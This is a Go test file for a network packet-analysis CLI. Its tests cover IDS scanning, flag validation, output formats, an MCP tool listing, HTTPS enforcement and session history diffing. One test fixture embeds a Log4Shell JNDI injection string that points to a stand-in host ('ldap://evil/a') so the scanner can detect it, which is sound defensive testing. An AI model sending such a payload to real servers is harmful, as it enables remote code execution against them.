package cmd

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/loudmumble/lamprey/internal/darkwarden"
)

func TestScanCleanJSONStdout(t *testing.T) {
	pkt := buildRawPacket(50000, 80, []byte("GET /?q=${jndi:ldap://evil/a} HTTP/1.1\r\nHost: x\r\n\r\n"))
	path := writeTempPcap(t, pkt)

	stdout, stderr, err := executeCmd("scan", path)
	if err != nil {
		t.Fatalf("scan failed: %v (stderr=%s)", err, stderr)
	}
	var matches []map[string]interface{}
	if err := json.Unmarshal([]byte(stdout), &matches); err != nil {
		t.Fatalf("scan stdout is not pure JSON: %v\nstdout=%s", err, stdout)
	}
	if len(matches) == 0 {
		t.Error("expected at least 1 Log4Shell IDS match")
	}
	if !strings.Contains(stderr, "Scanned") {
		t.Errorf("expected status line on stderr, got %q", stderr)
	}
}

func TestAnalyzeUpfrontValidationAndHTTPWithoutReassemble(t *testing.T) {
	pkt := buildRawPacket(50000, 80, []byte("GET /hello HTTP/1.1\r\nHost: example.com\r\n\r\n"))
	path := writeTempPcap(t, pkt)
	outFile := filepath.Join(t.TempDir(), "should_not_exist.json")

	// Invalid --fail-on must fail BEFORE writing -o
	if _, _, err := executeCmd("analyze", path, "-o", outFile, "--fail-on", "bogus"); err == nil {
		t.Fatal("expected error for invalid --fail-on")
	}
	if _, err := os.Stat(outFile); !os.IsNotExist(err) {
		t.Error("output file was created despite invalid --fail-on")
	}

	// Invalid --format must fail upfront
	if _, _, err := executeCmd("analyze", path, "--format", "xml"); err == nil {
		t.Fatal("expected error for invalid --format")
	}

	// --http must still extract HTTP transactions when --reassemble=false --tls=false --ids=false
	stdout, _, err := executeCmd("analyze", path, "--reassemble=false", "--tls=false", "--ids=false", "--http=true")
	if err != nil {
		t.Fatalf("analyze failed: %v", err)
	}
	if !strings.Contains(stdout, "HTTP Transactions") || !strings.Contains(stdout, "/hello") {
		t.Errorf("expected HTTP Transactions section with /hello, got:\n%s", stdout)
	}

	// All 6 output formats must succeed cleanly
	for _, f := range []string{"json", "table", "csv", "yaml", "sarif", "html"} {
		out, _, err := executeCmd("analyze", path, "--format", f)
		if err != nil || strings.TrimSpace(out) == "" {
			t.Errorf("format %s failed: err=%v len=%d", f, err, len(out))
		}
	}
}

func TestMCPStdioToolsListSchemasAndNotifications(t *testing.T) {
	in := strings.Join([]string{
		`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`,
		`{"jsonrpc":"2.0","method":"notifications/initialized"}`,
		`{"jsonrpc":"2.0","method":"notifications/unknown_should_be_silent"}`,
		`{"jsonrpc":"2.0","id":2,"method":"tools/list"}`,
	}, "\n") + "\n"

	var out bytes.Buffer
	if err := runMCPStdio(strings.NewReader(in), &out); err != nil {
		t.Fatalf("runMCPStdio: %v", err)
	}
	lines := strings.Split(strings.TrimSpace(out.String()), "\n")
	if len(lines) != 2 {
		t.Fatalf("expected exactly 2 JSON-RPC responses (no reply to notifications), got %d:\n%s", len(lines), out.String())
	}
	if !strings.Contains(lines[1], `"rules_file"`) || !strings.Contains(lines[1], `"redact"`) || !strings.Contains(lines[1], `"format"`) {
		t.Errorf("tools/list missing documented tool parameters: %s", lines[1])
	}
}

func TestDarkwardenEnforcesHTTPS(t *testing.T) {
	if _, err := darkwarden.Enroll(context.Background(), "http://insecure.local:8443", "tok", []byte("not-a-pem")); err == nil || !strings.Contains(err.Error(), "https://") {
		t.Errorf("expected https:// enforcement error, got: %v", err)
	}
}

func TestHistoryListAndDiffEndToEnd(t *testing.T) {
	storePath := filepath.Join(t.TempDir(), "sessions.jsonl")
	pcap1 := writeTempPcap(t, buildRawPacket(50000, 80, []byte("GET / HTTP/1.1\r\nHost: a\r\n\r\n")))
	pcap2 := writeTempPcap(t,
		buildRawPacket(50000, 80, []byte("GET / HTTP/1.1\r\nHost: a\r\n\r\n")),
		buildRawPacket(50001, 4444, []byte("password=supersecret")),
	)

	if _, _, err := executeCmd("analyze", pcap1, "--save", storePath); err != nil {
		t.Fatalf("analyze 1 failed: %v", err)
	}
	if _, _, err := executeCmd("analyze", pcap2, "--save", storePath); err != nil {
		t.Fatalf("analyze 2 failed: %v", err)
	}

	listOut, _, err := executeCmd("history", "list", storePath)
	if err != nil {
		t.Fatalf("history list failed: %v", err)
	}
	if !strings.Contains(listOut, "[0]") || !strings.Contains(listOut, "[1]") {
		t.Errorf("expected 2 sessions in history list, got:\n%s", listOut)
	}

	diffOut, _, err := executeCmd("history", "diff", storePath)
	if err != nil {
		t.Fatalf("history diff failed: %v", err)
	}
	if !strings.Contains(diffOut, "10.0.0.1:4444") {
		t.Errorf("expected new port 10.0.0.1:4444 in diff output, got:\n%s", diffOut)
	}
}

func TestStreamingAnalyzeWorkerParity(t *testing.T) {
	pcap := writeTempPcap(t,
		buildRawPacket(50000, 80, []byte("GET /a HTTP/1.1\r\nHost: x\r\n\r\n")),
		buildRawPacket(50001, 80, []byte("GET /b HTTP/1.1\r\nHost: x\r\n\r\n")),
		buildRawPacket(50002, 22, []byte("SSH-2.0-OpenSSH_9.0\r\n")),
	)
	out1, _, err := executeCmd("analyze", pcap, "--workers", "1")
	if err != nil {
		t.Fatalf("workers=1 failed: %v", err)
	}
	out4, _, err := executeCmd("analyze", pcap, "--workers", "4")
	if err != nil {
		t.Fatalf("workers=4 failed: %v", err)
	}
	var m1, m4 map[string]interface{}
	if err := json.Unmarshal([]byte(out1), &m1); err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal([]byte(out4), &m4); err != nil {
		t.Fatal(err)
	}
	if m1["packet_count"] != m4["packet_count"] {
		t.Errorf("packet_count mismatch between workers=1 and workers=4: %v vs %v", m1["packet_count"], m4["packet_count"])
	}
}
